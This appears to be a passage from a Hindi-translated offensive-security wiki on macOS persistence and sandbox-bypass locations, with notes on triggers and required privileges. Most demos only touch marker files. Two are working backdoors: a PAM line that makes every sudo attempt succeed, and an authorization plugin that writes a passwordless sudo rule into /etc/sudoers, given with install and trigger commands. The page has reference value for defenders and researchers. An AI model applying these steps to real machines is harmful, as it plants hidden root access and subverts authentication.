लेख: [कस्टम URL स्कीम के ज़रिए रिमोट Mac का शोषण (Objective-See)](https://objective-see.org/blog/blog_0x38.html)<sup>[[52]](#references)</sup>

- सैंडबॉक्स को बायपास करने में उपयोगी: [✅](https://emojipedia.org/check-mark-button)
  - ट्रिगर तब होता है जब पीड़ित किसी लिंक पर क्लिक करता है (जैसे Chrome/Brave/Safari में) या पंजीकृत प्रकार की फ़ाइल खोलता है
- TCC बायपास: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-29"></span>स्थान

- ऐप बंडल की `Info.plist` में **`CFBundleURLTypes`/`CFBundleURLSchemes`** (कस्टम URL स्कीम) या **`CFBundleDocumentTypes`** (फ़ाइल एक्सटेंशन/UTI) घोषित होना
- प्रति-उपयोगकर्ता प्रभावी डिफ़ॉल्ट **`~/Library/Preferences/com.apple.LaunchServices/com.apple.launchservices.secure.plist`** (`LSHandlers` ऐरे) में दिखाई दे सकते हैं। URL स्कीम के लिए डिफ़ॉल्ट चुनने का Apple-समर्थित API `LSSetDefaultHandlerForURLScheme` है; उस plist को सीधे लिखना पंजीकरण या कैश अपडेट करने का दस्तावेज़ीकृत तरीका नहीं है।

#### <span class="translation-source-anchor" id="description--exploitation-21"></span>विवरण और शोषण

Launch Services पंजीकृत ऐप की `Info.plist` से URL स्कीम और दस्तावेज़ संबंधी दावे प्राप्त करता है। [Apple की पंजीकरण मार्गदर्शिका](https://developer.apple.com/library/archive/documentation/Carbon/Conceptual/LaunchServicesConcepts/LSCTasks/LSCTasks.html) के अनुसार, पंजीकरण तब हो सकता है जब Finder ऐप को खोजता है, बूट या लॉगिन के समय, या किसी स्पष्ट पंजीकरण API के ज़रिए; किसी ऐप को कहीं लिख भर देने से तुरंत ट्रिगर होने की गारंटी नहीं है। पंजीकरण के बाद, मेल खाता URL या दस्तावेज़ खोलने पर चुना हुआ हैंडलर ऐप लॉन्च हो सकता है; यह उपयोगकर्ता की डिफ़ॉल्ट हैंडलर पसंद और macOS की सामान्य लॉन्च जाँचों के अधीन है। समर्थित `LSSetDefaultHandlerForURLScheme` API उपयोगकर्ता की पसंद का URL हैंडलर बदलता है; इससे नई डाली गई ऐप अपने-आप निष्पादित नहीं होती।<sup>[[52]](#references)</sup>

```bash
# Inspect known handlers without registering an app or changing defaults
/System/Library/Frameworks/CoreServices.framework/Frameworks/LaunchServices.framework/Support/lsregister -dump | grep -A3 "scheme:"
```

macOS 26.5.2 वाले शोध Mac पर कोई ऐप पंजीकृत नहीं किया गया और न ही हैंडलर की कोई प्राथमिकता बदली गई। किसी वास्तविक हैंडलर का परीक्षण करने के लिए, अस्थायी उपयोगकर्ता खाता इस्तेमाल करें, विशिष्ट स्कीम वाली केवल-मार्कर ऐप पंजीकृत करें, उसका URL चलाएँ, फिर ऐप और उसका पंजीकरण हटा दें।

फ़ाइल एक्सटेंशन और URL स्कीम हैंडलरों की गहराई से सूची बनाने/दुरुपयोग करने के लिए, देखें:

{{#ref}}
macos-security-and-privilege-escalation/macos-file-extension-apps.md
{{#endref}}

<a id="python-startup-files-pth--usercustomize--sitecustomize"></a>

### <span class="translation-source-anchor" id="python-startup-files-pth--start--usercustomize--sitecustomize"></span>Python स्टार्टअप फ़ाइलें (`.pth` / `.start` / `usercustomize` / `sitecustomize`)

लेख: [https://docs.python.org/3/library/site.html](https://docs.python.org/3/library/site.html)<sup>[[56]](#references)</sup>

- सैंडबॉक्स को बायपास करने में उपयोगी: [✅](https://emojipedia.org/check-mark-button)
  - यह तब चलता है जब संबंधित Python इंटरप्रेटर में वह साइट डायरेक्टरी सक्षम करके उसे शुरू किया जाता है; यह ट्रिगर सभी वर्चुअल एनवायरनमेंट, Python बिल्ड या स्टार्टअप फ़्लैग पर लागू नहीं होता
- TCC बायपास: [🔴](https://emojipedia.org/large-red-circle)
  - यह उस प्रक्रिया के विशेषाधिकारों/TCC के साथ चलता है जिसने इंटरप्रेटर शुरू किया

#### <span class="translation-source-anchor" id="location-30"></span>स्थान

- **`$(python3 -m site --user-site)/*.pth`** (macOS फ्रेमवर्क बिल्ड: `~/Library/Python/<X.Y>/lib/python/site-packages/`)
  - रूट की आवश्यकता नहीं (उपयोगकर्ता द्वारा लिखने योग्य)
  - **ट्रिगर**: इस Python बिल्ड का उसके उपयोगकर्ता साइट सक्षम होने पर शुरू होना; `site` मॉड्यूल सक्रिय साइट डायरेक्टरी में मौजूद `.pth` फ़ाइलों को संसाधित करता है
- **`<site-packages>/*.start`** (Python 3.15+; उपयोगकर्ता या इंटरप्रेटर साइट डायरेक्टरी)
  - **ट्रिगर**: ऐसी डायरेक्टरी शामिल करने वाले और `site` लोड करने वाले इंटरप्रेटर का शुरू होना।<sup>[[58]](#references)[[59]](#references)</sup>
- **`<user-site>/usercustomize.py`**
  - रूट की आवश्यकता नहीं
  - **ट्रिगर**: उपयोगकर्ता साइट सक्षम होने पर शुरू होना (`site` द्वारा अपने-आप आयात)
- **`<prefix>/site-packages/sitecustomize.py`** (जैसे `/opt/homebrew/lib/python3.13/site-packages/`, या सिस्टम पथ)
  - इंटरप्रेटर के स्थान के आधार पर रूट/व्यवस्थापक विशेषाधिकारों की आवश्यकता हो सकती है
  - **ट्रिगर**: ऐसी साइट डायरेक्टरी शामिल करने वाले इंटरप्रेटर का शुरू होना

#### <span class="translation-source-anchor" id="description--exploitation-22"></span>विवरण और शोषण

शुरू होते समय, Python सामान्यतः `site` आयात करता है और अपनी सक्रिय `site-packages` डायरेक्टरियों में `.pth` फ़ाइलें खोजता है। पथ जोड़ने के अलावा, `.pth` की `import ` से शुरू होने वाली पंक्ति Python कोड चलाती है, भले ही नामित मॉड्यूल का अन्यथा कभी उपयोग न किया जाए। Python `sitecustomize` को आयात करने की भी कोशिश करता है और, **जब उपयोगकर्ता साइट सक्षम हो**, `usercustomize` को भी।<sup>[[56]](#references)</sup> ट्रिगर, संशोधित डायरेक्टरी देखने वाले इंटरप्रेटर का बाद में शुरू होना है। `-S` `site` प्रसंस्करण को बंद करता है; `-s`, `-I` या `PYTHONNOUSERSITE`, **उपयोगकर्ता-साइट** वाले विकल्पों को बंद करते हैं। `-I` आम तौर पर वैश्विक `sitecustomize` को बंद नहीं करता। वर्चुअल एनवायरनमेंट उपयोगकर्ता साइट को भी बाहर रख सकते हैं। विशिष्ट इंटरप्रेटर के लिए `python3 -m site` देखें।

**Python 3.15 और उसके बाद के संस्करणों** में, किसी साइट डायरेक्टरी में `<name>.start` भी हो सकता है, जिसमें `pkg.mod:callable` एंट्री पॉइंट हो। site मॉड्यूल उस मॉड्यूल को आयात करता है और इंटरप्रेटर शुरू होते समय बिना आर्ग्युमेंट वाले फ़ंक्शन को कॉल करता है, भले ही एप्लिकेशन उस पैकेज को कभी आयात न करे। उदाहरण के लिए, `foo.start` में `foo.submod:initialize` होने पर उपयोगकर्ता कोड से पहले `foo.submod.initialize()` चलाया जाता है। सक्रिय साइट डायरेक्टरी में लिख सकने वाला पैकेज या व्यक्ति इस स्टार्टअप पथ का उपयोग कर सकता है; यह केवल macOS तक सीमित नहीं है। जब `foo.start`, `foo.pth` के साथ मौजूद हो, तो Python 3.15+ `.pth` की import पंक्तियों को छोड़कर `.start` एंट्री का उपयोग करता है, जबकि पुराने इंटरप्रेटर `.start` को अनदेखा करके `.pth` पंक्ति चलाते हैं। इंटरप्रेटरों में व्हील का परीक्षण करते समय संस्करणों का यह अंतर महत्वपूर्ण है।<sup>[[58]](#references)[[59]](#references)[[60]](#references)</sup>

निम्न PoC को macOS 26.5.2 पर चलाया गया था। इस परीक्षण के लिए `PYTHONUSERBASE` उपयोगकर्ता साइट को एक अस्थायी डायरेक्टरी में ले जाता है; किसी वास्तविक उपयोगकर्ता साइट में बदलाव नहीं किया जाता:

```python
import os, pathlib, subprocess, tempfile

with tempfile.TemporaryDirectory(prefix='ht-python-site-') as root:
    env = os.environ.copy()
    env['PYTHONUSERBASE'] = root
    env.pop('PYTHONNOUSERSITE', None)
    user_site = pathlib.Path(subprocess.check_output(
        ['python3', '-m', 'site', '--user-site'], env=env, text=True
    ).strip())
    user_site.mkdir(parents=True)
    pth_marker = pathlib.Path(root) / 'pth.marker'
    user_marker = pathlib.Path(root) / 'user.marker'
    (user_site / 'ht_probe.pth').write_text(
        'import pathlib; pathlib.Path(' + repr(str(pth_marker)) + ').touch()\n'
    )
    (user_site / 'usercustomize.py').write_text(
        'import pathlib; pathlib.Path(' + repr(str(user_marker)) + ').touch()\n'
    )
    subprocess.run(['python3', '-c', 'pass'], env=env, check=True)
    print('pth:', pth_marker.exists(), 'usercustomize:', user_marker.exists())
```

दोनों मार्कर दिखाई दिए। इस परीक्षण में `-s`, `-I` या `-S` के साथ दोहराने पर उपयोगकर्ता-साइट के दोनों **मार्कर** दिखाई नहीं दिए। वैश्विक साइट डायरेक्टरी में मौजूद `sitecustomize` का परीक्षण नहीं किया गया।

## <span class="translation-source-anchor" id="root-sandbox-bypass"></span>रूट सैंडबॉक्स बायपास

> [!TIP]
> यहाँ आपको **सैंडबॉक्स बायपास** के लिए उपयोगी शुरुआती स्थान मिलेंगे, जो आपको **किसी फ़ाइल में लिखकर** कुछ निष्पादित करने देता है, जिसके लिए **रूट** होना और/या अन्य **अजीब शर्तें** पूरी करना ज़रूरी है।

### <span class="translation-source-anchor" id="periodic"></span>आवधिक

> [!CAUTION]
> **ऐतिहासिक तंत्र:** macOS 26.5.2 परीक्षण मशीन पर `/usr/sbin/periodic`, `/etc/defaults/periodic.conf`, `/etc/periodic`, और `com.apple.periodic-*` लॉन्च डेमन मौजूद नहीं हैं। यह न मानें कि वर्तमान सिस्टम पर `/etc/periodic` बनाने से उसकी सामग्री शेड्यूल हो जाएगी। नीचे दिए गए उदाहरण का उपयोग करने से पहले, लक्ष्य रिलीज़ पर कमांड और सक्षम शेड्यूलर—दोनों की जाँच करें।

लेख: [https://theevilbit.github.io/beyond/beyond_0019/](https://theevilbit.github.io/beyond/beyond_0019/)<sup>[[27]](#references)</sup>

- सैंडबॉक्स बायपास करने में उपयोगी: [🟠](https://emojipedia.org/large-orange-circle)
  - लेकिन आपके पास रूट अधिकार होने चाहिए
- TCC बायपास: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-31"></span>स्थान

- `/etc/periodic/daily`, `/etc/periodic/weekly`, `/etc/periodic/monthly`, `/usr/local/etc/periodic`
  - रूट आवश्यक
  - **ट्रिगर**: निर्धारित समय आने पर
- `/etc/daily.local`, `/etc/weekly.local` या `/etc/monthly.local`
  - रूट आवश्यक
  - **ट्रिगर**: निर्धारित समय आने पर

#### <span class="translation-source-anchor" id="description--exploitation-23"></span>विवरण और शोषण

पुराने रिलीज़ में, आवधिक स्क्रिप्ट (**`/etc/periodic`**) `/System/Library/LaunchDaemons/com.apple.periodic*` में मौजूद **लॉन्च डेमन** द्वारा शेड्यूल की जाती थीं। macOS Big Sur 11.5 से, आवधिक रनर ने आवधिक डायरेक्टरियों में मौजूद स्क्रिप्ट को हर फ़ाइल के **स्वामी** के रूप में निष्पादित किया, जिससे विशेषाधिकार बढ़ाने का एक पुराना रास्ता बंद हो गया।<sup>[[27]](#references)</sup> नीचे दिए गए कमांड और डायरेक्टरी सूचीकरण ऐतिहासिक आउटपुट हैं, macOS 26.5.2 परीक्षण के परिणाम नहीं।

```bash
# Launch daemons that will execute the periodic scripts
ls -l /System/Library/LaunchDaemons/com.apple.periodic*
-rw-r--r--  1 root  wheel  887 May 13 00:29 /System/Library/LaunchDaemons/com.apple.periodic-daily.plist
-rw-r--r--  1 root  wheel  895 May 13 00:29 /System/Library/LaunchDaemons/com.apple.periodic-monthly.plist
-rw-r--r--  1 root  wheel  891 May 13 00:29 /System/Library/LaunchDaemons/com.apple.periodic-weekly.plist

# The scripts located in their locations
ls -lR /etc/periodic
total 0
drwxr-xr-x  11 root  wheel  352 May 13 00:29 daily
drwxr-xr-x   5 root  wheel  160 May 13 00:29 monthly
drwxr-xr-x   3 root  wheel   96 May 13 00:29 weekly

/etc/periodic/daily:
total 72
-rwxr-xr-x  1 root  wheel  1642 May 13 00:29 110.clean-tmps
-rwxr-xr-x  1 root  wheel   695 May 13 00:29 130.clean-msgs
[...]

/etc/periodic/monthly:
total 24
-rwxr-xr-x  1 root  wheel   888 May 13 00:29 199.rotate-fax
-rwxr-xr-x  1 root  wheel  1010 May 13 00:29 200.accounting
-rwxr-xr-x  1 root  wheel   606 May 13 00:29 999.local

/etc/periodic/weekly:
total 8
-rwxr-xr-x  1 root  wheel  620 May 13 00:29 999.local
```

**`/etc/defaults/periodic.conf`** में बताई गई अन्य आवधिक स्क्रिप्ट भी निष्पादित की जाएँगी:

```bash
grep "Local scripts" /etc/defaults/periodic.conf
daily_local="/etc/daily.local"				# Local scripts
weekly_local="/etc/weekly.local"			# Local scripts
monthly_local="/etc/monthly.local"			# Local scripts
```

पुराने सिस्टम पर, जहाँ `periodic` और उसके लॉन्च डेमन इंस्टॉल और सक्षम थे, `/etc/daily.local`, `/etc/weekly.local`, और `/etc/monthly.local` निष्पादन के अतिरिक्त रास्ते थे। बिना कोई बदलाव करने वाली एक सुरक्षित जाँच यह है:

```bash
test -x /usr/sbin/periodic && ls /System/Library/LaunchDaemons/com.apple.periodic-*.plist
```

> [!WARNING]
> स्वामित्व-आधारित नियम सीधे आवधिक डायरेक्टरियों में मौजूद स्क्रिप्ट पर लागू होता था। ऐतिहासिक `999.local` रैपर `/etc/daily.local`, `/etc/weekly.local`, या `/etc/monthly.local` को उसी स्वामित्व-जाँच के बिना सोर्स करता था; जब शेड्यूलर रूट के रूप में चलता था, तो ये स्थानीय फ़ाइलें रूट के रूप में चलती थीं। यह अंतर और Big Sur 11.5 में हुआ बदलाव [मूल शोध](https://theevilbit.github.io/beyond/beyond_0019/) में दर्ज हैं। जब `periodic` मौजूद न हो, तो इनमें से किसी भी पथ को सक्रिय नहीं मानना चाहिए।

### PAM

लेख: [Linux Hacktricks PAM](../linux-hardening/software-information/pam-pluggable-authentication-modules.md)\
लेख: [https://theevilbit.github.io/beyond/beyond_0005/](https://theevilbit.github.io/beyond/beyond_0005/)<sup>[[28]](#references)</sup>

- सैंडबॉक्स को बायपास करने के लिए उपयोगी: [🟠](https://emojipedia.org/large-orange-circle)
  - लेकिन आपके पास रूट एक्सेस होना ज़रूरी है
- TCC बायपास: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-32"></span>स्थान

- रूट एक्सेस हमेशा ज़रूरी है

#### <span class="translation-source-anchor" id="description--exploitation-24"></span>विवरण और शोषण

चूँकि PAM macOS के भीतर आसान निष्पादन की तुलना में **स्थायित्व** और मैलवेयर पर अधिक केंद्रित है, इसलिए यह ब्लॉग विस्तृत विवरण नहीं देगा, **इस तकनीक को बेहतर ढंग से समझने के लिए लेख पढ़ें**।<sup>[[28]](#references)</sup>

PAM मॉड्यूल जाँचें:

```bash
ls -l /etc/pam.d
```

PAM का दुरुपयोग करके स्थायित्व/विशेषाधिकार-वृद्धि की तकनीक अपनाना इतना आसान है कि बस /etc/pam.d/sudo मॉड्यूल में बदलाव करके शुरुआत में यह पंक्ति जोड़ दें:

```bash
auth       sufficient     pam_permit.so
```

तो यह कुछ इस तरह **दिखेगा** :

```bash
# sudo: auth account password session
auth       sufficient     pam_permit.so
auth       include        sudo_local
auth       sufficient     pam_smartcard.so
auth       required       pam_opendirectory.so
account    required       pam_permit.so
password   required       pam_deny.so
session    required       pam_permit.so
```

और इसलिए **`sudo` का उपयोग करने की हर कोशिश सफल होगी**।

> [!CAUTION]
> ध्यान दें कि यह निर्देशिका TCC से सुरक्षित है, इसलिए बहुत संभावना है कि उपयोगकर्ता को पहुँच की अनुमति माँगने वाला संकेत दिखाई देगा।

एक और अच्छा उदाहरण su है, जहाँ आप देख सकते हैं कि PAM मॉड्यूल को पैरामीटर देना भी संभव है (और आप इस फ़ाइल में बैकडोर भी बना सकते हैं):

```bash
cat /etc/pam.d/su
# su: auth account session
auth       sufficient     pam_rootok.so
auth       required       pam_opendirectory.so
account    required       pam_group.so no_warn group=admin,wheel ruser root_only fail_safe
account    required       pam_opendirectory.so no_check_shell
password   required       pam_opendirectory.so
session    required       pam_launchd.so
```

### <span class="translation-source-anchor" id="authorization-plugins"></span>प्राधिकरण प्लगइन्स

लेख: [https://theevilbit.github.io/beyond/beyond_0028/](https://theevilbit.github.io/beyond/beyond_0028/)<sup>[[29]](#references)</sup>\
लेख: [https://posts.specterops.io/persistent-credential-theft-with-authorization-plugins-d17b34719d65](https://posts.specterops.io/persistent-credential-theft-with-authorization-plugins-d17b34719d65)<sup>[[30]](#references)</sup>

- सैंडबॉक्स को बायपास करने के लिए उपयोगी: [🟠](https://emojipedia.org/large-orange-circle)
  - लेकिन आपके पास रूट एक्सेस होना और अतिरिक्त कॉन्फ़िगरेशन करना ज़रूरी है
- TCC बायपास: ???

#### <span class="translation-source-anchor" id="location-33"></span>स्थान

- `/Library/Security/SecurityAgentPlugins/`
  - रूट आवश्यक है
  - प्लगइन का उपयोग करने के लिए प्राधिकरण डेटाबेस को कॉन्फ़िगर करना भी आवश्यक है

#### <span class="translation-source-anchor" id="description--exploitation-25"></span>विवरण और शोषण

आप एक प्राधिकरण प्लगइन बना सकते हैं, जो स्थायित्व बनाए रखने के लिए उपयोगकर्ता के लॉग इन करने पर निष्पादित होगा। इनमें से कोई प्लगइन बनाने के तरीके के बारे में अधिक जानकारी के लिए पिछले लेख देखें (और सावधान रहें, खराब तरीके से लिखा गया प्लगइन आपको अपने सिस्टम से बाहर कर सकता है और आपको रिकवरी मोड से अपने Mac को साफ़ करना पड़ सकता है)।<sup>[[29]](#references)[[30]](#references)</sup>

```objectivec
// Compile the code and create a real bundle
// gcc -bundle -framework Foundation main.m -o CustomAuth
// mkdir -p CustomAuth.bundle/Contents/MacOS
// mv CustomAuth CustomAuth.bundle/Contents/MacOS/

#import <Foundation/Foundation.h>

__attribute__((constructor)) static void run()
{
    NSLog(@"%@", @"[+] Custom Authorization Plugin was loaded");
    system("echo \"%staff ALL=(ALL) NOPASSWD:ALL\" >> /etc/sudoers");
}
```

लोड किए जाने वाले स्थान पर बंडल **ले जाएँ** :

```bash
cp -r CustomAuth.bundle /Library/Security/SecurityAgentPlugins/
```

अंत में, इस प्लगइन को लोड करने के लिए **नियम** जोड़ें:

```bash
cat > /tmp/rule.plist <<EOF
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
            <key>class</key>
            <string>evaluate-mechanisms</string>
            <key>mechanisms</key>
            <array>
                <string>CustomAuth:login,privileged</string>
            </array>
        </dict>
</plist>
EOF

security authorizationdb write com.asdf.asdf < /tmp/rule.plist
```

**`evaluate-mechanisms`** प्राधिकरण फ़्रेमवर्क को बताएगा कि उसे **प्राधिकरण के लिए किसी बाहरी तंत्र को कॉल करना** होगा। इसके अलावा, **`privileged`** इसे रूट के रूप में निष्पादित करवाएगा।

इसे इस तरह ट्रिगर करें:

```bash
security authorize com.asdf.asdf
```

और फिर **staff समूह को sudo** एक्सेस मिलना चाहिए (पुष्टि करने के लिए `/etc/sudoers` पढ़ें)।

### Man.conf

लेख: [https://theevilbit.github.io/beyond/beyond_0030/](https://theevilbit.github.io/beyond/beyond_0030/)<sup>[[31]](#references)</sup>

- सैंडबॉक्स को बायपास करने के लिए उपयोगी: [🟠](https://emojipedia.org/large-orange-circle)
  - लेकिन आपके पास रूट एक्सेस होना चाहिए और उपयोगकर्ता को man का इस्तेमाल करना होगा
- TCC बायपास: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-34"></span>स्थान

- **`/private/etc/man.conf`**
  - रूट आवश्यक है
  - **`/private/etc/man.conf`**: man का उपयोग किए जाने पर

#### <span class="translation-source-anchor" id="description--exploit-3"></span>विवरण और शोषण

कॉन्फ़िगरेशन फ़ाइल **`/private/etc/man.conf`** यह बताती है कि man के दस्तावेज़ फ़ाइलें खोलते समय किस बाइनरी/स्क्रिप्ट का उपयोग करना है। इसलिए निष्पादन योग्य फ़ाइल का पथ बदला जा सकता है, ताकि जब भी उपयोगकर्ता कुछ दस्तावेज़ पढ़ने के लिए man का उपयोग करे, तो एक बैकडोर निष्पादित हो जाए।<sup>[[31]](#references)</sup>

उदाहरण के लिए, **`/private/etc/man.conf`** में यह सेट करें:

```
MANPAGER /tmp/view
```

और फिर `/tmp/view` को इस तरह बनाएँ:

```bash
#!/bin/zsh

touch /tmp/manconf

/usr/bin/less -s
```

### Apache2

**लेख**: [https://theevilbit.github.io/beyond/beyond_0025/](https://theevilbit.github.io/beyond/beyond_0025/)<sup>[[32]](#references)</sup>

- सैंडबॉक्स को बायपास करने के लिए उपयोगी: [🟠](https://emojipedia.org/large-orange-circle)
  - लेकिन आपको रूट होना चाहिए और Apache चल रहा होना चाहिए
- TCC बायपास: [🔴](https://emojipedia.org/large-red-circle)
  - Httpd के पास एंटाइटलमेंट नहीं हैं

#### <span class="translation-source-anchor" id="location-35"></span>स्थान

- **`/etc/apache2/httpd.conf`**
  - रूट आवश्यक
  - ट्रिगर: Apache2 शुरू होने पर

#### <span class="translation-source-anchor" id="description--exploit-4"></span>विवरण और एक्सप्लॉइट

आप `/etc/apache2/httpd.conf` में इस तरह की एक पंक्ति जोड़कर मॉड्यूल लोड करने का निर्देश दे सकते हैं:<sup>[[32]](#references)</sup>

```bash
LoadModule my_custom_module /Users/Shared/example.dylib "My Signature Authority"
```

इस तरह आपका कंपाइल किया हुआ मॉड्यूल Apache द्वारा लोड किया जाएगा। बस, या तो आपको **उस पर Apple का मान्य प्रमाणपत्र लगाकर हस्ताक्षर करना होगा**, या सिस्टम में **एक नया विश्वसनीय प्रमाणपत्र जोड़ना होगा** और उसी से **हस्ताक्षर करना होगा**।

फिर, यदि आवश्यक हो, तो यह सुनिश्चित करने के लिए कि सर्वर शुरू हो, आप यह चला सकते हैं:

```bash
sudo launchctl load -w /System/Library/LaunchDaemons/org.apache.httpd.plist
```

Dylb के लिए कोड उदाहरण:

```objectivec
#include <stdio.h>
#include <syslog.h>

__attribute__((constructor))
static void myconstructor(int argc, const char **argv)
{
     printf("[+] dylib constructor called from %s\n", argv[0]);
     syslog(LOG_ERR, "[+] dylib constructor called from %s\n", argv[0]);
}
```

### <span class="translation-source-anchor" id="bsm-audit-framework"></span>BSM ऑडिट फ़्रेमवर्क

विवरण: [https://theevilbit.github.io/beyond/beyond_0031/](https://theevilbit.github.io/beyond/beyond_0031/)<sup>[[33]](#references)</sup>

- सैंडबॉक्स को बायपास करने के लिए उपयोगी: [🟠](https://emojipedia.org/large-orange-circle)
  - लेकिन आपको रूट होना चाहिए, auditd चल रहा होना चाहिए और चेतावनी उत्पन्न करनी होगी
- TCC बायपास: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-36"></span>स्थान

- **`/etc/security/audit_warn`**
  - रूट आवश्यक
  - **ट्रिगर**: जब auditd किसी चेतावनी का पता लगाता है

#### <span class="translation-source-anchor" id="description--exploit-5"></span>विवरण और एक्सप्लॉइट

जब भी auditd किसी चेतावनी का पता लगाता है, तो स्क्रिप्ट **`/etc/security/audit_warn`** **चलाई जाती है**। इसलिए आप इसमें अपना पेलोड जोड़ सकते हैं।<sup>[[33]](#references)</sup>

```bash
echo "touch /tmp/auditd_warn" >> /etc/security/audit_warn
```

आप `sudo audit -n` से ज़बरदस्ती चेतावनी उत्पन्न कर सकते हैं।

### <span class="translation-source-anchor" id="startup-items"></span>स्टार्टअप आइटम

> [!CAUTION] > **यह अब पुराना हो चुका है, इसलिए इन डायरेक्टरी में कुछ भी नहीं मिलना चाहिए।**

**StartupItem** एक डायरेक्टरी है, जिसे `/Library/StartupItems/` या `/System/Library/StartupItems/` में रखा जाना चाहिए। यह डायरेक्टरी तैयार हो जाने पर, इसमें दो विशिष्ट फ़ाइलें होनी चाहिए:

1. एक **rc स्क्रिप्ट**: स्टार्टअप के समय चलाया जाने वाला शेल स्क्रिप्ट।
2. एक **plist फ़ाइल**, जिसका विशिष्ट नाम `StartupParameters.plist` है और जिसमें विभिन्न कॉन्फ़िगरेशन सेटिंग्स होती हैं।

सुनिश्चित करें कि rc स्क्रिप्ट और `StartupParameters.plist` फ़ाइल, दोनों **StartupItem** डायरेक्टरी में सही ढंग से रखी गई हों, ताकि स्टार्टअप प्रक्रिया उन्हें पहचानकर इस्तेमाल कर सके।

{{#tabs}}
{{#tab name="StartupParameters.plist"}}

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple Computer//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>Description</key>
        <string>This is a description of this service</string>
    <key>OrderPreference</key>
        <string>None</string> <!--Other req services to execute before this -->
    <key>Provides</key>
    <array>
        <string>superservicename</string> <!--Name of the services provided by this file -->
    </array>
</dict>
</plist>
```

{{#endtab}}

{{#tab name="superservicename"}}

```bash
#!/bin/sh
. /etc/rc.common

StartService(){
    touch /tmp/superservicestarted
}

StopService(){
    rm /tmp/superservicestarted
}

RestartService(){
    echo "Restarting"
}

RunService "$1"
```

{{#endtab}}
{{#endtabs}}

### ~~emond~~

> [!CAUTION]
> मुझे यह घटक अपने macOS में नहीं मिल रहा है, इसलिए अधिक जानकारी के लिए लेख देखें।

लेख: [https://theevilbit.github.io/beyond/beyond_0023/](https://theevilbit.github.io/beyond/beyond_0023/)<sup>[[34]](#references)</sup>

Apple द्वारा शुरू किया गया **emond** एक लॉगिंग तंत्र है, जो अविकसित या शायद परित्यक्त लगता है, फिर भी उपलब्ध है। हालाँकि यह Mac एडमिनिस्ट्रेटर के लिए विशेष रूप से उपयोगी नहीं है, यह अस्पष्ट सेवा थ्रेट एक्टर्स के लिए छिपकर बने रहने का एक तरीका हो सकती है, जिस पर अधिकांश macOS एडमिन की नज़र शायद न पड़े।<sup>[[34]](#references)</sup>

जिन लोगों को इसके अस्तित्व की जानकारी है, उनके लिए **emond** के किसी भी दुर्भावनापूर्ण उपयोग की पहचान करना आसान है। इस सेवा का सिस्टम LaunchDaemon एक ही डायरेक्टरी में चलाने के लिए स्क्रिप्ट खोजता है। इसकी जाँच के लिए यह कमांड इस्तेमाल किया जा सकता है:

```bash
ls -l /private/var/db/emondClients
```

### ~~XQuartz~~

लेख: [https://theevilbit.github.io/beyond/beyond_0018/](https://theevilbit.github.io/beyond/beyond_0018/)<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="location-37"></span>स्थान

- **`/opt/X11/etc/X11/xinit/privileged_startx.d`**
  - रूट एक्सेस आवश्यक
  - **ट्रिगर**: XQuartz के साथ

#### <span class="translation-source-anchor" id="description--exploit-6"></span>विवरण और एक्सप्लॉइट

XQuartz **अब macOS में इंस्टॉल नहीं होता**, इसलिए अधिक जानकारी के लिए लेख देखें।<sup>[[3]](#references)</sup>

### ~~kext~~

> [!CAUTION]
> kext इंस्टॉल करना इतना जटिल है—रूट एक्सेस के साथ भी—कि इसे एक्सप्लॉइट के बिना सैंडबॉक्स से बच निकलने या सिस्टम में बने रहने की व्यावहारिक तकनीक नहीं माना जाता।

#### <span class="translation-source-anchor" id="location-38"></span>स्थान

KEXT को स्टार्टअप आइटम के रूप में इंस्टॉल करने के लिए, इसे **निम्नलिखित में से किसी एक स्थान पर इंस्टॉल करना आवश्यक है**:

- `/System/Library/Extensions`
  - OS X ऑपरेटिंग सिस्टम में शामिल KEXT फ़ाइलें।
- `/Library/Extensions`
  - तृतीय-पक्ष सॉफ़्टवेयर द्वारा इंस्टॉल की गई KEXT फ़ाइलें।

आप वर्तमान में लोड की गई kext फ़ाइलों की सूची इस कमांड से देख सकते हैं:

```bash
kextstat #List loaded kext
kextload /path/to/kext.kext #Load a new one based on path
kextload -b com.apple.driver.ExampleBundle #Load a new one based on path
kextunload /path/to/kext.kext
kextunload -b com.apple.driver.ExampleBundle
```

अधिक जानकारी के लिए, [**कर्नेल एक्सटेंशन के बारे में यह अनुभाग देखें**](macos-security-and-privilege-escalation/mac-os-architecture/index.html#i-o-kit-drivers)।

### ~~amstoold~~

विवरण: [https://theevilbit.github.io/beyond/beyond_0029/](https://theevilbit.github.io/beyond/beyond_0029/)<sup>[[35]](#references)</sup>

#### <span class="translation-source-anchor" id="location-39"></span>स्थान

- **`/usr/local/bin/amstoold`**
  - रूट आवश्यक

#### <span class="translation-source-anchor" id="description--exploitation-26"></span>विवरण और शोषण

जाहिर है, `plist` `/System/Library/LaunchAgents/com.apple.amstoold.plist` एक XPC सेवा उपलब्ध कराते समय इस बाइनरी का उपयोग कर रहा था... बात यह थी कि वह बाइनरी मौजूद नहीं थी, इसलिए आप वहाँ कुछ रख सकते थे और XPC सेवा के कॉल होने पर आपकी बाइनरी कॉल की जाती।<sup>[[35]](#references)</sup>

अब मुझे यह अपने macOS में नहीं मिल रहा है।

### ~~xsanctl~~

विवरण: [https://theevilbit.github.io/beyond/beyond_0015/](https://theevilbit.github.io/beyond/beyond_0015/)<sup>[[36]](#references)</sup>

#### <span class="translation-source-anchor" id="location-40"></span>स्थान

- **`/Library/Preferences/Xsan/.xsanrc`**
  - रूट आवश्यक
  - **ट्रिगर**: सेवा चलने पर (शायद ही कभी)

#### <span class="translation-source-anchor" id="description--exploit-7"></span>विवरण और शोषण

जाहिर है, इस स्क्रिप्ट को चलाना बहुत आम नहीं है और मुझे यह अपने macOS में भी नहीं मिली, इसलिए अधिक जानकारी के लिए विवरण देखें।<sup>[[36]](#references)</sup>

### ~~/etc/rc.common~~

